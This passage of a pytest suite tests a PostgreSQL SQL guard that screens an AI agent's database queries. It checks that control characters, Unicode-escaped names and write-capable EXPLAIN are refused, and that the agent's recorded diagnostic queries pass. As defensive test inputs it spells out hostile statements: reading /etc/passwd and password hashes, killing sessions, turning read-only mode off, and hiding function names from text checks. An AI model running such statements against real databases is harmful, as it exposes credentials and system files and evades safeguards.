        # reads this file's string literals, does not take a spelling the general check has
        # always read differently when it follows a space.
        sql = form.format("ANALY" + "SE")
        assert block_reason(sql) or read_only_block_reason(sql, plan_only=True)

    @pytest.mark.parametrize(
        "sql",
        [
            "EXPLAIN SELECT * FROM orders WHERE id = 1",
            "EXPLAIN (VERBOSE, FORMAT JSON) SELECT * FROM pg_stat_activity",
            "EXPLAIN (COSTS false) SELECT 1",
            "SELECT 'EXPLAIN ANALYZE' AS note",
            "SELECT pid FROM pg_stat_activity",
            "SHOW max_connections",
        ],
    )
    def test_a_plan_only_explain_and_every_other_read_stay_allowed(self, sql):
        assert block_reason(sql) is None
        assert read_only_block_reason(sql, plan_only=True) is None

    @pytest.mark.parametrize(
        ("sql", "reason_contains"),
        [
            ("EXPLAIN ANALYZE UPDATE orders SET x = 1", "changes database state"),
            ("EXPLAIN (ANALYZE) SELECT * INTO t2 FROM t", "changes database state"),
            ("SELECT pg_terminate_backend(1)", "Executor action"),
        ],
    )
    def test_the_reason_a_write_was_refused_for_is_kept(self, sql, reason_contains):
        assert reason_contains in read_only_block_reason(sql, plan_only=True)


@pytest.mark.parametrize("sql", ["SELECT 1", "SHOW max_connections", "EXPLAIN SELECT 1"])
def test_an_error_in_the_name_visitor_refuses_the_statement(monkeypatch, sql):
    def broken(self, node):
        raise RuntimeError("unexpected node shape")

    monkeypatch.setattr("aurora_pg_guardrails.allowlist._SensitiveNameVisitor.__call__", broken)
    reason = block_reason(sql)
    assert reason is not None and reason.startswith("SQL could not be parsed by the PostgreSQL")


# ---------------------------------------------------------------------------
# Control characters: a NUL ends the text the parser reads
# ---------------------------------------------------------------------------

_CONTROL_CHARACTERS = [
    "\x00",
    "\x01",
    "\x08",
    "\x0e",
    "\x1b",
    "\x1f",
    "\x7f",
]


class TestControlCharacters:
    @pytest.mark.parametrize("char", _CONTROL_CHARACTERS)
    def test_a_control_character_hides_nothing_from_either_guard(self, char):
        """The parser reads a C string, so a NUL ends the statement it sees. The text is refused
        before any parse-tree check can be shown a shortened statement."""
        sql = f'SELECT 1{char}, "pg_terminate_backend"(pid) FROM pg_stat_activity'
        assert "control character" in (block_reason(sql) or "")
        assert "control character" in (read_only_block_reason(sql) or "")

    @pytest.mark.parametrize("char", _CONTROL_CHARACTERS)
    def test_a_control_character_in_a_harmless_statement_is_refused_too(self, char):
        assert _blocked(f"SELECT 1{char}")
        assert read_only_block_reason(f"SELECT 1{char}") is not None

    @pytest.mark.parametrize("char", ["\t", "\n", "\r", "\x0c", "\x0b"])
    def test_ordinary_white_space_is_still_allowed(self, char):
        sql = f"SELECT{char}1"
        assert block_reason(sql) is None
        assert read_only_block_reason(sql) is None


class TestTheEventWalkFunctionsAreAdmitted:
    """The AgentEats Agent called these on the 23 November event walk and the function list had
    never admitted them: ``regexp_replace`` (query text normalized from ``pg_stat_activity``),
    ``clock_timestamp`` (Midweek sample time), ``pg_get_expr`` (Sunday column defaults),
    ``pg_get_userbyid`` (Friday relation owners) and ``txid_current_snapshot`` (Sunday). Each
    statement below is the agent's own, as recorded."""

    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT left(regexp_replace(coalesce(query,''),'\\s+',' ','g'),140) AS q, state, count(*) AS n FROM pg_stat_activity WHERE backend_type='client backend' GROUP BY 1,2 ORDER BY n DESC LIMIT 20",
            "select clock_timestamp()::text as sample_at, queryid::text as qid, calls, left(query,60) as q from pg_stat_statements where query ilike 'SET statement_timeout%' order by calls desc limit 5",
            "select pid, usename, application_name, state, wait_event_type||':'||coalesce(wait_event,'-') as wait, (now()-xact_start)::text as xact_age, (now()-query_start)::text as q_age, cardinality(pg_blocking_pids(pid)) as blockers, pg_blocking_pids(pid)::text as blocking_pids, left(regexp_replace(query,'\\s+',' ','g'),180) as q from pg_stat_activity where backend_type='client backend' and pid<>pg_backend_pid() order by xact_start nulls last limit 40",
            "select a.attname, format_type(a.atttypid,a.atttypmod) as typ, a.attnotnull, pg_get_expr(d.adbin,d.adrelid) as default_expr, a.attnum from pg_attribute a left join pg_attrdef d on d.adrelid=a.attrelid and d.adnum=a.attnum where a.attrelid='weekend.checkout_orders'::regclass and a.attnum>0 and not a.attisdropped order by a.attnum",
            "SELECT n.nspname, c.relname, c.relkind::text AS kind, has_table_privilege(current_user, c.oid, 'SELECT') AS can_select, pg_get_userbyid(c.relowner) AS owner FROM pg_class c JOIN pg_namespace n ON n.oid=c.relnamespace WHERE n.nspname NOT IN ('pg_catalog','information_schema','pg_toast') AND c.relkind IN ('r','v','m','p','f') ORDER BY 1,2",
            "select pid, usename, application_name, state, backend_type, backend_xmin::text as backend_xmin, age(backend_xmin)::text as xmin_age, xact_start::text, state_change::text, now()-xact_start as xact_dur, backend_start::text, left(regexp_replace(coalesce(query,''),'\\s+',' ','g'),120) as q from pg_stat_activity where datname='workshop' or backend_xmin is not null order by backend_xmin::text::bigint nulls last",
            "select (select count(*) from pg_prepared_xacts) as prepared_count, (select coalesce(string_agg(gid||'@'||prepared::text,'; '),'none') from pg_prepared_xacts) as prepared_detail, txid_current_snapshot()::text as snap, pg_current_wal_lsn()::text as cur_lsn, now()::text as read_at",
        ],
    )
    def test_the_agents_own_statement_is_allowed(self, sql):
        assert (block_reason(sql) or read_only_block_reason(sql, plan_only=True)) is None

    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT pg_read_file('/etc/passwd')",
            "SELECT pg_read_binary_file('postgresql.conf')",
            "SELECT set_config('default_transaction_read_only', 'off', false)",
            "SELECT txid_current()",
            "SELECT pg_get_userbyid(10), pg_terminate_backend(1234)",
            "SELECT regexp_replace(pg_read_file('x'), 'a', 'b')",
        ],
    )
    def test_a_dangerous_function_stays_refused_beside_them(self, sql):
        assert block_reason(sql) is not None, sql


class TestTheParseTreeIsPostgresqlsOwn:
    """The guard reads PostgreSQL 17's grammar through ``pgparse``, whose JSON counts offsets in
    bytes, leaves out empty fields and does not tag every struct. ``parse_sql`` hides each of
    those, and these tests hold what the rules read from it."""

    def test_a_statements_extent_is_counted_in_characters(self):
        sql = "SELECT 'é日本😀' AS x ; -- 😀\nSELECT 'é' AS y"
        first, second = parse_sql(sql)
        assert sql[first.stmt_location : first.stmt_location + first.stmt_len] == (
            "SELECT 'é日本😀' AS x "
        )
        assert sql[second.stmt_location :].strip().endswith("SELECT 'é' AS y")
        assert second.stmt_len == 0

    def test_a_parse_error_names_its_message_and_index(self):
        with pytest.raises(Exception, match=r'^syntax error at or near "SELEC", at index 0$'):
            parse_sql("SELEC 1")
        with pytest.raises(Exception, match=r"^syntax error at end of input$"):
            parse_sql("SELECT (")

    def test_a_deeply_nested_statement_is_walked_without_recursion(self):
        depth = 1500
        sql = "SELECT " + "abs(" * depth + "1" + ")" * depth
        assert len(allowlist._function_calls(sql)) == depth

    def test_an_empty_string_and_a_zero_read_as_values_not_as_absent(self):
        constant = parse_sql("SELECT '', 0")[0].stmt.targetList
        assert constant[0].val.val.sval == ""
        assert constant[1].val.val.ival == 0

    def test_a_struct_field_without_a_tag_is_still_the_node_it_is(self):
        assert allowlist._function_calls("CALL pg_terminate_backend(1)") == [
            ("pg_terminate_backend",)
        ]
        assert (read_only_block_reason("CALL pg_terminate_backend(1)") or "").startswith(
            "ending or cancelling a session"
        )
        union = "SELECT 1 UNION SELECT rolpassword FROM pg_authid"
        assert block_reason(union) == "Reading credential catalogs is not permitted"
        modifying = "WITH x AS (INSERT INTO t VALUES (1) RETURNING *) SELECT * FROM x"
        assert (read_only_block_reason(modifying) or "").startswith("This statement changes")
        locking = "SELECT * FROM (SELECT 1) a UNION SELECT * FROM t FOR UPDATE"
        assert "Row-locking" in (block_reason(locking) or "")

    def test_a_name_the_guard_does_not_use_is_not_a_node_class(self):
        with pytest.raises(AttributeError):
            _ = allowlist.ast.Strng

    def test_the_walk_is_breadth_first(self):
        order: list[str] = []

        class Recorder(allowlist.Visitor):
            def visit_RangeVar(self, ancestors, node):
                del ancestors
                order.append(node.relname)

        Recorder()(parse_sql("SELECT * FROM (SELECT 1 FROM deep) s JOIN shallow ON true"))
        assert order == ["shallow", "deep"]


class TestAUnicodeEscapeOpenerIsRefusedAnywhereInAMaintenanceStatement:
    """The parser's scanner is not exposed, so ``U&"`` and ``U&'`` are found in the text. That
    refuses the opener in a comment, a string or a quoted name too, which the scanner's own
    tokens allowed: a refusal the labs never meet, in place of a gap."""

    ESCAPE = "Unicode-escaped identifiers and strings (U&) are not permitted in"

    @pytest.mark.parametrize(
        "sql",
        [
            'VACUUM orders -- u&"x"',
            "VACUUM orders /* U&'x' */",
            'VACUUM orders; -- U&"x"',
            "VACUUM \"U&'abc'\"",
            "ANALYZE orders -- u&'a'",
            'REINDEX INDEX orders_idx /* U&"a" */',
            "CREATE INDEX i ON orders (a) WHERE b = 'U&\"x\"'",
        ],
    )
    def test_an_opener_in_a_comment_or_a_name_is_refused(self, sql):
        assert (block_reason(sql) or "").startswith(self.ESCAPE), sql

    @pytest.mark.parametrize(
        "sql",
        [
            "VACUUM orders -- plain note",
            "VACUUM orders /* U and & apart */",
            "VACUUM orders; -- é 日本 😀",
            'VACUUM "é"',
            "ANALYZE orders -- a & b",
        ],
    )
    def test_text_without_an_opener_is_not_refused_for_one(self, sql):
        assert self.ESCAPE not in (block_reason(sql) or ""), sql


class TestAFunctionNamedByQuoteOrEscapeIsRefusedByTheTree:
    """Layer 1 matches ``pg_sleep(`` in the text. A quoted or Unicode-escaped name has no such
    text, so only the call read from the parse tree refuses it."""

    @pytest.mark.parametrize(
        ("sql", "name"),
        [
            ('SELECT "pg_sleep"(1)', "pg_sleep"),
            ('SELECT U&"pg\\005fsleep"(1)', "pg_sleep"),
            ('SELECT pg_catalog."pg_sleep"(1)', "pg_catalog.pg_sleep"),
            ('SELECT 1 WHERE "pg_sleep"(1) IS NULL', "pg_sleep"),
        ],
    )
    def test_the_call_the_text_rules_cannot_read_is_refused(self, sql, name):
        assert block_reason(sql) == f"Function {name} is not on the diagnostic function allowlist"


# One statement for each kind of struct-valued field the JSON leaves untagged, and the other
# shapes that carry them: names, types, aliases, clauses, JSON and DDL.
_TREE_SHAPES = (
    'SELECT CAST(x AS numeric(10, 2)), y::text COLLATE "C" FROM t a JOIN u b ON true',
    "SELECT * FROM t AS a (c1, c2), LATERAL (SELECT 1) AS s, generate_series(1, 2) AS g",
    "SELECT count(*) OVER w, sum(x) OVER (PARTITION BY y ORDER BY z) FROM t WINDOW w AS ()",
    "WITH RECURSIVE r(n) AS (SELECT 1 UNION ALL SELECT n + 1 FROM r) SEARCH DEPTH FIRST BY n "
    "SET o CYCLE n SET c USING p SELECT * FROM r",
    "SELECT * INTO new_t FROM t",
    "CREATE TABLE a AS SELECT 1",
    "CREATE TABLE t (a int COLLATE \"C\", b numeric(5, 2)[], c text[3] DEFAULT 'x') "
    "PARTITION BY RANGE (a)",
    "CREATE FOREIGN TABLE f (a int) SERVER s",
    "CREATE TABLE p PARTITION OF t FOR VALUES FROM (1) TO (2)",
    "CREATE DOMAIN d AS text COLLATE \"C\" CHECK (VALUE <> '')",
    "CREATE FUNCTION f(a int) RETURNS TABLE (b int) LANGUAGE sql AS 'select 1'",
    "CREATE FUNCTION f() RETURNS SETOF text LANGUAGE sql AS 'select 1'",
    "INSERT INTO t AS x (a) VALUES (1) ON CONFLICT (a) WHERE a > 0 DO UPDATE SET a = 2 RETURNING *",
    "UPDATE t SET a = 1 FROM u WHERE t.id = u.id",
    "DELETE FROM t USING u WHERE t.id = u.id",
    "MERGE INTO t USING u ON t.id = u.id WHEN MATCHED THEN DELETE",
    "CALL f(1)",
    "ALTER ROLE r SET search_path = a",
    "ALTER ROLE r IN DATABASE d SET work_mem = '1MB'",
    "ALTER DATABASE d SET work_mem = '1MB'",
    "ALTER SYSTEM SET work_mem = '1MB'",
    "ALTER TABLE t OWNER TO r",
    "ALTER TABLE t ADD COLUMN c int, ADD FOREIGN KEY (c) REFERENCES u (id)",
    "ALTER TABLE t ATTACH PARTITION p FOR VALUES IN (1)",
    "ALTER DEFAULT PRIVILEGES GRANT SELECT ON TABLES TO r",
    "GRANT SELECT ON t TO r",
    "ALTER INDEX i DEPENDS ON EXTENSION x",
    "CREATE PUBLICATION p FOR TABLE t, TABLES IN SCHEMA s",
    "CREATE TRIGGER g AFTER INSERT ON t FOR EACH ROW EXECUTE FUNCTION f()",
    "CREATE POLICY p ON t USING (true)",
    "CREATE VIEW v AS SELECT 1",
    "CREATE SEQUENCE s OWNED BY t.c",
    "CREATE RULE r AS ON INSERT TO t DO NOTHING",
    "CREATE TYPE c AS (a int)",
    "CREATE INDEX i ON t (lower(a)) WHERE a > 0",
    "REINDEX TABLE t",
    "VACUUM (VERBOSE) t (a)",
    "CLUSTER t USING i",
    "COPY t (a) TO STDOUT",
    "REFRESH MATERIALIZED VIEW m",
    "SELECT JSON_OBJECT('a': 1 RETURNING jsonb), JSON_ARRAY(1, 2), JSON_VALUE(j, '$.a')",
    "SELECT JSON_OBJECTAGG(k: v), JSON_ARRAYAGG(v) FROM t",
    "SELECT * FROM JSON_TABLE(j, '$' COLUMNS (a int PATH '$.a' DEFAULT 1 ON EMPTY)) AS jt",
    "SELECT j IS JSON OBJECT, JSON_QUERY(j, '$.a' WITH WRAPPER) FROM t",
    "SELECT * FROM t TABLESAMPLE system (1)",
    "SELECT a FROM t FOR UPDATE OF t",
    "SELECT * FROM t UNION SELECT * FROM u",
    "EXPLAIN (ANALYZE) SELECT 1",
    "DO $$ BEGIN NULL; END $$",
    "COMMENT ON TABLE t IS 'x'",
    "SECURITY LABEL ON TABLE t IS 'x'",
    "CREATE ROLE r",
    "ALTER OPERATOR FAMILY f USING btree ADD OPERATOR 1 <(int, int)",
)


def _raw_nodes(value, parent=""):
    """Every ``(tag, body)`` in ``pgparse``'s own JSON, and each untagged struct as the
    ``(parent_tag, field, body)`` it sits in."""
    if isinstance(value, list):
        for item in value:
            yield from _raw_nodes(item, parent)
    elif isinstance(value, dict) and len(value) == 1 and next(iter(value))[:1].isupper():
        tag, body = next(iter(value.items()))
        if tag == "List":
            yield from _raw_nodes(body.get("items", []), parent)
            return
        yield from _raw_body(tag, body)


def _raw_body(tag, body):
    yield "node", tag, body
    for field, value in body.items():
        for item in value if isinstance(value, list) else [value]:
            if isinstance(item, dict) and item:
                single = len(item) == 1 and next(iter(item))[:1].isupper()
                if not single:
                    yield "untagged", (tag, field), item
        yield from _raw_nodes(value, tag)


def _walk_statement(sql):
    for entry in pgparse.parse(sql):
        yield from _raw_body("RawStmt", entry)


class TestTheNodeSchemaCoversWhatTheParserReturns:
    """``allowlist.py`` carries the node schema of the ``pgparse`` it was generated from
    (``scripts/generate-guard-node-schema.py``). A rule reads fields by name, and a struct the
    JSON leaves untagged is a node of its own class only if the schema names it."""

    def test_the_schema_is_the_one_of_the_installed_parser(self):
        installed = importlib.metadata.version("pgparse")
        assert allowlist._SCHEMA_PGPARSE_VERSION == installed, (
            "regenerate the node schema: python scripts/generate-guard-node-schema.py "
            f"--write pgparse-{installed}.tar.gz"
        )

    @pytest.mark.parametrize("sql", _TREE_SHAPES)
    def test_every_untagged_struct_has_a_class(self, sql):
        for kind, where, _body in _walk_statement(sql):
            if kind == "untagged" and where[0] != "A_Const":  # its value is read as ``val``
                assert where in allowlist._UNTAGGED_FIELDS, f"{where} is untagged and unnamed"

    @pytest.mark.parametrize("sql", _TREE_SHAPES)
    def test_every_json_key_is_a_field_of_its_class(self, sql):
        for kind, where, body in _walk_statement(sql):
            if kind == "node" and where != "A_Const":
                unknown = set(body) - allowlist._FIELD_NAMES[where] - {"location"}
                assert not unknown, f"{where} returned {sorted(unknown)} the schema lacks"

    @pytest.mark.parametrize("sql", _TREE_SHAPES)
    def test_no_node_in_the_walk_is_without_a_class(self, sql):
        seen = []

        class Everything(allowlist.Visitor):
            def __getattr__(self, name):
                if not name.startswith("visit_"):
                    raise AttributeError(name)
                return lambda ancestors, node: seen.append(node._tag)

        Everything()(parse_sql(sql))
        assert seen
        assert "" not in seen, f"a node without a class in {sql}"

    def test_a_struct_field_reads_as_its_postgresql_class(self):
        statement = parse_sql("SELECT x::numeric(5) FROM t a")[0].stmt
        assert type(statement.targetList[0].val.typeName).__name__ == "TypeName"
        assert type(statement.fromClause[0].alias).__name__ == "Alias"


class TestAMisspeltFieldFailsInsteadOfReadingAsAbsent:
    def test_a_field_the_node_has_but_this_statement_leaves_out_reads_as_none(self):
        statement = parse_sql("SELECT 1")[0].stmt
        assert statement.whereClause is None
        assert statement.fromClause is None

    def test_a_name_that_is_not_a_field_raises(self):
        statement = parse_sql("SELECT 1")[0].stmt
        with pytest.raises(AttributeError, match="SelectStmt has no field 'whereClaus'"):
            _ = statement.whereClaus
        with pytest.raises(AttributeError):
            _ = parse_sql("SELECT 1")[0].stmt.targetList[0].val.val.nope

    def test_a_field_of_another_class_is_not_a_field_of_this_one(self):
        with pytest.raises(AttributeError):
            _ = parse_sql("SELECT * FROM t")[0].stmt.fromClause[0].funcname

    def test_a_rule_that_reads_a_misspelt_field_refuses_the_statement(self, monkeypatch):
        def misspelt(self, ancestors, node):
            del ancestors
            _ = node.relnam

        monkeypatch.setattr(allowlist._SensitiveNameVisitor, "visit_RangeVar", misspelt)
        reason = block_reason("SELECT * FROM orders")
        assert (reason or "").startswith("SQL could not be parsed by the PostgreSQL safety parser")
        assert "relnam" in reason


class TestEveryVisitorRefusesWhenARuleReadsAMisspeltField:
    """A visitor that raises must refuse the statement, at each place the guard walks the tree,
    whether it is asked through ``block_reason``, ``read_only_block_reason`` or an executor."""

    PARSER_FAILURE = "SQL could not be parsed by the PostgreSQL safety parser"

    @staticmethod
    def _misspell(monkeypatch, visitor, node_class):
        def misspelt(self, ancestors, node):
            del ancestors
            _ = node.relnam

        monkeypatch.setattr(visitor, f"visit_{node_class}", misspelt, raising=False)

    def test_the_locking_clause_walk_refuses(self, monkeypatch):
        self._misspell(monkeypatch, allowlist._LockingClauseVisitor, "SelectStmt")
        sql = "SELECT 1 FROM orders"
        assert (block_reason(sql) or "").startswith(self.PARSER_FAILURE)
        with pytest.raises(SqlBlockedError, match="could not be parsed"):
            GuardedExecutor(RecordingExecutor()).run(sql)

    def test_the_write_node_walk_in_the_advisory_check_refuses(self, monkeypatch):
        self._misspell(monkeypatch, allowlist._WriteNodeVisitor, "SelectStmt")
        sql = "SELECT 1 FROM orders"
        assert (read_only_block_reason(sql) or "").startswith(self.PARSER_FAILURE)
        with pytest.raises(SqlBlockedError, match="could not be parsed"):
            ReadOnlyExecutor(GuardedExecutor(RecordingExecutor())).run(sql)

    def test_the_write_node_walk_in_the_statement_matcher_refuses(self, monkeypatch):
        self._misspell(monkeypatch, allowlist._WriteNodeVisitor, "SelectStmt")
        assert (block_reason("SELECT 1 FROM orders") or "").startswith(self.PARSER_FAILURE)
